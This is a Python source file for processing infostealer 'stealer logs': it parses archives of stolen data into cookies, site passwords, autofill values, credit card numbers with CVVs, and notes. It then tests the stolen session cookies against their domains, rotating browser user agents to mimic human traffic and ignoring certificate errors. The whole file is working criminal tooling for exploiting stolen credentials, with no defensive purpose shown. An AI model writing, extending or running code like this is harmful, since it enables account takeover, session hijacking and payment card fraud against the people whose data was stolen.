import os
import requests
import random
import zipfile
import logging

logging.basicConfig(filename="parser_errors.log", level=logging.ERROR)

def parse_log_file(filepath):
    """
    Parse a stealer log file or ZIP archive to extract cookies, passwords, autofills, credit cards, and notes.
    """
    cookies = []
    passwords = []
    autofills = []
    credit_cards = []
    notes = []
    other_lines = []

    def parse_lines(lines):
        for line in lines:
            line = line.strip()
            if not line:
                continue
            if line.startswith("cookie|"):
                parts = line.split("|", 2)
                if len(parts) == 3 and "=" in parts[2]:
                    cookies.append({"domain": parts[1], "value": parts[2]})
            elif line.startswith("password|"):
                parts = line.split("|", 3)
                if len(parts) == 4:
                    passwords.append({
                        "site": parts[1],
                        "username": parts[2],
                        "password": parts[3]
                    })
            elif line.startswith("autofill|"):
                parts = line.split("|", 2)
                if len(parts) == 3:
                    autofills.append({
                        "field": parts[1],
                        "value": parts[2]
                    })
            elif line.startswith("cc|"):
                parts = line.split("|", 5)
                if len(parts) == 5:
                    credit_cards.append({
                        "number": parts[1],
                        "exp": parts[2],
                        "cvv": parts[3],
                        "name": parts[4]
                    })
            elif line.startswith("note|"):
                parts = line.split("|", 2)
                if len(parts) == 3:
                    notes.append({
                        "title": parts[1],
                        "content": parts[2]
                    })
            else:
                other_lines.append(line)

    try:
        if zipfile.is_zipfile(filepath):
            with zipfile.ZipFile(filepath, "r") as z:
                for name in z.namelist():
                    if name.endswith(".txt"):
                        with z.open(name) as f:
                            lines = (l.decode("utf-8", errors="ignore") for l in f)
                            parse_lines(lines)
        else:
            with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                parse_lines(f)
    except Exception as e:
        logging.error(f"Error parsing {filepath}: {e}")
        raise

    return {
        "cookies": cookies,
        "passwords": passwords,
        "autofills": autofills,
        "credit_cards": credit_cards,
        "notes": notes,
        "other_lines": other_lines
    }

USER_AGENTS = [
    # Chrome on Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    # Chrome on Mac
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_3_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/605.1.15",
    # Firefox on Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    # Firefox on Mac
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13.3; rv:124.0) Gecko/20100101 Firefox/124.0",
    # Edge on Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
    # Safari on Mac
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_3_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.4 Safari/605.1.15",
    # Chrome on Android
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    # Chrome on iPhone
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/124.0.0.0 Mobile/15E148 Safari/604.1",
    # Firefox on Android
    "Mozilla/5.0 (Android 13; Mobile; rv:124.0) Gecko/124.0 Firefox/124.0",
    # Safari on iPad
    "Mozilla/5.0 (iPad; CPU OS 16_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.4 Mobile/15E148 Safari/604.1",
]

def get_random_user_agent():
    """
    Returns a random user agent string from the USER_AGENTS list.
    """
    return random.choice(USER_AGENTS)

def validate_cookies(cookies):
    """
    Validate cookies by sending a request to their domain.
    Handles any domain, including those without HTTPS or with invalid certificates.
    Rotates user agents for each request to mimic human browsing.
    Expects cookies as a list of dicts: {'domain': ..., 'value': ...}
    Returns a list of dicts: {'domain': ..., 'value': ..., 'valid': True/False, 'reason': ...}
    """
    validated = []
    for cookie in cookies:
        domain = cookie.get("domain")
        value = cookie.get("value")
        if "=" not in value or not domain:
            validated.append({**cookie, "valid": False, "reason": "Invalid format"})
            continue
        name, val = value.split("=", 1)
        # Try HTTPS first, then HTTP if HTTPS fails
        for scheme in ("https", "http"):
            url = f"{scheme}://{domain}"
            headers = {
                "User-Agent": get_random_user_agent(),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Connection": "keep-alive",
                "Upgrade-Insecure-Requests": "1",
            }
            try:
                resp = requests.get(
                    url,
                    cookies={name: val},
                    timeout=5,
                    verify=False,  # Accept invalid SSL certificates
                    allow_redirects=True,
                    headers=headers
                )
                if resp.ok:
                    validated.append({**cookie, "valid": True, "reason": f"{scheme.upper()} OK"})
                    break
            except Exception as e:
                last_error = str(e)
                logging.error(f"Cookie validation error for {domain}: {e}")
        else:
            validated.append({**cookie, "valid": False, "reason": last_error if 'last_error' in locals() else "Unknown error"})
    return validated
